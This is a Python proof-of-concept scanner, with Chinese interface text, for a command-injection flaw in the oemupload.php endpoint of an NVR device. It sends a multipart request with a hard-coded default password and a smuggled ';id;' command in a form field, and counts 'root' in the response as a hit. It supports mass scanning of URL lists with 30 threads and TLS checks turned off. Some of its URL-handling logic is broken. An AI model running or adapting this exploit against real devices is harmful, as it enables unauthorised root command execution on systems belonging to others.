import textwrap
import requests
from multiprocessing.dummy import Pool
import argparse
import warnings
from urllib3.exceptions import InsecureRequestWarning
warnings.filterwarnings("ignore", category=InsecureRequestWarning)
def main(url):
    domain = f"{url}/oemupload.php"
    body = f"""------WebKitFormBoundaryYrqVrkjRl2AHEKXG
    Content-Disposition: form-data; name="pwd"
    nvrmini2260------WebKitFormBoundaryYrqVrkjRl2AHEKXG
    Content-Disposition: form-data; name="url"
    ;id;------WebKitFormBoundaryYrqVrkjRl2AHEKXG
    Content-Disposition: form-data; name="file"; filename="33.php"
    Content-Type: audio/mp3
    1------WebKitFormBoundaryYrqVrkjRl2AHEKXG--"""

    header = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML,like Gecko) Chrome / 120.0.0.0Safari / 537.36",
    "Content-Type": f"multipart/form-data; boundary=----WebKitFormBoundaryYrqVrkjRl2AHEKXG",
    "Content-Length": str(len(body))
       }
    try:
     request=requests.post(domain,body,header,verify=False,timeout=5)
     request.encoding = "utf-8"
     if(request.status_code == 200 and "root" in request.text):
       print(f"[+]漏洞存在:{url}")
     else:
       print(f"[-]漏洞不存在:{url}")

    except Exception as e:
     pass
if __name__ == '__main__':
 banner = """ 
░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░
░░░░█        ██         █   ███████     ████████████░░░░
░░░░ █      █  █       █    ██     ██        ██     ░░░░
░░░░  █    █     █    █     ███████          ██     ░░░░
░░░░   █  █       █  █      ██     ██    ██  ██     ░░░░
░░░░    ██         ██       ███████      ██████     ░░░░
░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░      
"""
print(banner)
parser = argparse.ArgumentParser(description='代码执行的一个工具',
                                 formatter_class=argparse.RawDescriptionHelpFormatter,
                                 epilog=textwrap.dedent('''使用说明: 将漏洞验证内容编写至POCS.py文件'''))
parser.add_argument("-u", "--url", dest="url", help="请输入的要检测的URL")
parser.add_argument("-f","--file",dest="file",help="输入一个文件")
args = parser.parse_args()
lines=[]
if args.url:
    if "http://" or "https://" in args.url:
        main(args.url)
    else:
         args.url = f"http://{args.url}"
         main(args.url)
elif args.file:
  try:
     with open(args.file,"r") as f:
        for line in f:
            line = line.strip()
            if "http://" or "https://" in line:
                lines.append(line)
            else:
                args.url = f"http://{args.line}"
                lines.append(line)
  except Exception as e:
      pass
pool = Pool(30)
pool.map(main, lines)